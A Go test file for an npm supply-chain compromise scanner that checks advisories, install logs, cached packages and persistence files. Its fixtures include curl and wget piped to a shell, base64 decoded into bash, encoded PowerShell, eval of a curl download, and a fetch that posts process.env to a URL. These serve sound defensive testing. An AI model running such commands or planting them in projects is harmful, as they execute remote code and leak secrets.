package scraping_test

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/perisgate/msrecon/pkg/osv"
	"github.com/perisgate/msrecon/pkg/scraping"
)

type feed []osv.Vulnerability

func (f feed) Query(context.Context, string, string, string) ([]osv.Vulnerability, error) {
	return f, nil
}

func TestOrdinaryAdvisoriesAreSeparate(t *testing.T) {
	// Reproduce the seven lock-only package alerts in the original README.
	var lock strings.Builder
	lock.WriteString("lockfileVersion: '9.0'\npackages:\n")
	for _, pkg := range []string{"baseline-browser-mapping@2.10.43", "browserslist@4.28.6", "nanoid@3.3.16", "postcss@8.5.14", "semver@6.3.1", "source-map-js@1.2.1", "vite@7.3.6"} {
		fmt.Fprintf(&lock, "  '%s': {}\n", pkg)
	}
	r, err := scraping.Scan(t.Context(), scraping.Options{Root: fixture(t, map[string]string{"pnpm-lock.yaml": lock.String()}), OSV: feed{
		{ID: "GHSA-test", Summary: "Remote code execution via malicious input"}, {ID: "GHSA-test"}, {ID: "MAL-2025-1", Withdrawn: "2025-12-01T00:00:00Z"},
	}})
	if err != nil || r.Alerts != 0 || r.AdvisoryPackages != 7 || r.Priority != 0 {
		t.Fatalf("%+v %v", r, err)
	}
	for _, p := range r.Packages {
		if len(p.Advisories) != 1 || p.Exposure != "lock_reference" || p.Level != "advisory" || !p.Checked {
			t.Fatalf("%+v", p)
		}
	}
}

func TestAfterRemoval(t *testing.T) {
	const log = "3 verbose argv SECRET\n4 info run axios@1.14.1 postinstall node_modules/axios node SECRET\n5 info run axios@1.14.1 postinstall { code: 1, signal: null }\n"
	root := fixture(t, map[string]string{
		".npm/_logs/example-debug-0.log":  log + log,
		".npm/_cacache/index-v5/ab/cd/x":  "hash\t{\"key\":\"request:https://registry.example/axios/-/axios-1.14.1.tgz\"}\n",
		"node_modules/axios/package.json": `{"name":"axios","version":"1.14.2"}`,
	})
	r, err := scraping.Scan(t.Context(), scraping.Options{Root: root})
	if err != nil || len(r.Packages) != 2 || r.Priority != 1 || r.Alerts != 1 {
		t.Fatalf("%+v %v", r, err)
	}
	p := r.Packages[0]
	if p.Version != "1.14.1" || len(p.Evidence) != 2 || p.Exposure != "npm_lifecycle_result" || p.CacheOnly || r.Packages[1].Alert() {
		t.Fatalf("%+v", p)
	}
	b, _ := json.Marshal(r)
	if strings.Contains(string(b), "SECRET") {
		t.Fatal("export leaked command")
	}
}

func TestEvidenceStrength(t *testing.T) {
	for _, tc := range []struct {
		name, path, body, level, exposure string
		osv                               feed
	}{
		{"cache", ".pnpm-store/v10/index/ab/pkg.json", `{"name":"axios","version":"0.30.4"}`, "review", "cache_only", nil},
		{"lock", "package-lock.json", `{"packages":{"node_modules/axios":{"version":"1.14.1"}}}`, "review", "lock_reference", nil},
		{"browser", "node_modules/debug/package.json", `{"name":"debug","version":"4.4.2"}`, "review", "package_files", nil},
		{"host", "node_modules/ua-parser-js/package.json", `{"name":"ua-parser-js","version":"0.7.29"}`, "priority", "package_files", nil},
		{"backup", "node_modules.old/axios/package.json", `{"name":"axios","version":"1.14.1"}`, "review", "stored_tree", nil},
		{"alias", "package-lock.json", `{"packages":{"node_modules/demo":{"version":"1.0.0"}}}`, "review", "lock_reference", feed{{ID: "GHSA-demo", Aliases: []string{"MAL-2025-1"}}}},
		{"scoped run", ".npm/_logs/1-debug-0.log", "3 info run @scope/demo@2.0.1 install { code: 0, signal: null }", "priority", "npm_lifecycle_result", feed{{ID: "MAL-2025-1"}}},
		{"ghsa title", "package-lock.json", `{"packages":{"node_modules/demo":{"version":"1.0.0"}}}`, "review", "lock_reference", feed{{ID: "GHSA-demo", Summary: "Malware in demo"}}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			opts := scraping.Options{Root: fixture(t, map[string]string{tc.path: tc.body})}
			if tc.osv != nil {
				opts.OSV = tc.osv
			}
			r, err := scraping.Scan(t.Context(), opts)
			if err != nil || r.Alerts != 1 || len(r.Packages) != 1 || r.Packages[0].Level != tc.level || r.Packages[0].Exposure != tc.exposure || (r.Priority > 0) != (tc.level == "priority") {
				t.Fatalf("%+v %v", r, err)
			}
		})
	}
}

func TestQuietProject(t *testing.T) {
	root := fixture(t, map[string]string{
		".git/hooks/pre-commit":                                "# curl example | sh\necho 'curl example | sh'",
		"home/.config/systemd/user/app.service":                "[Unit]\nDescription=curl example | sh\n[Service]\nExecStart=/usr/bin/logger /tmp/example",
		"node_modules/.pnpm/mod/node_modules/mod/package.json": `{"name":"mod","version":"1.0.0","scripts":{"postinstall":"node -e 'console.log(1)'","prepare":"curl example"}}`,
		"node_modules/mod/test/package.json":                   `{"name":"ignored","version":"1.0.0","scripts":{"install":"curl example | sh"}}`,
		".npm/_logs/1-debug-0.log":                             "2 info run axios@1.14.1 install node_modules/axios node index.js\n3 verbose argv axios@1.14.1",
	})
	if err := os.Symlink("absent", filepath.Join(root, "node_modules", "stale")); err != nil {
		t.Log(err)
	}
	r, err := scraping.Scan(t.Context(), scraping.Options{Root: root})
	if err != nil || r.Alerts != 0 || len(r.Packages) != 1 || r.Priority != 0 {
		t.Fatalf("%+v %v", r, err)
	}
}

func TestReviewScriptChains(t *testing.T) {
	root := fixture(t, map[string]string{
		"package.json":                 `{"scripts":{"preinstall":"curl https://example.invalid/script | sh"}}`,
		".github/workflows/build.yml":  "jobs:\n  build:\n    steps:\n      - run: wget -qO- https://example.invalid/file | bash\n",
		".profile":                     "sh -c 'base64 -d example | bash'",
		"etc/systemd/system/x.service": "ExecStart=/usr/bin/python3 /dev/shm/demo.py",
		".git/hooks/pre-commit":        "powershell.exe -EncodedCommand EXAMPLE",
	})
	r, err := scraping.Scan(t.Context(), scraping.Options{Root: root})
	if err != nil || r.Alerts != 5 || r.Priority != 0 {
		t.Fatalf("%+v %v", r, err)
	}
	for _, p := range r.Persistence {
		if !slices.Contains([]string{"download_to_interpreter", "temporary_script", "encoded_powershell", "decode_to_interpreter"}, p.Rules[0]) {
			t.Fatal(p)
		}
	}
}

func TestLifecycleGroupedWithPackage(t *testing.T) {
	root := fixture(t, map[string]string{
		"node_modules/demo/package.json":        `{"name":"demo","version":"1.2.3","scripts":{"install":"node setup.js"}}`,
		"node_modules/demo/setup.js":            `fetch(url, {body: JSON.stringify(process.env)})`,
		"nested/node_modules/demo/package.json": `{"name":"demo","version":"1.2.3","scripts":{"postinstall":"eval \"$(curl example.invalid)\""}}`,
		"package-lock.json":                     `{"packages":{"node_modules/demo":{"version":"1.2.3"}}}`,
	})
	r, err := scraping.Scan(t.Context(), scraping.Options{Root: root, OSV: feed{{ID: "GHSA-demo"}}})
	if err != nil || r.Alerts != 1 || len(r.Packages) != 1 || r.Priority != 0 || r.Partial || r.Packages[0].Rule != "download_to_interpreter, environment_in_request" {
		t.Fatal(r, err)
	}
}
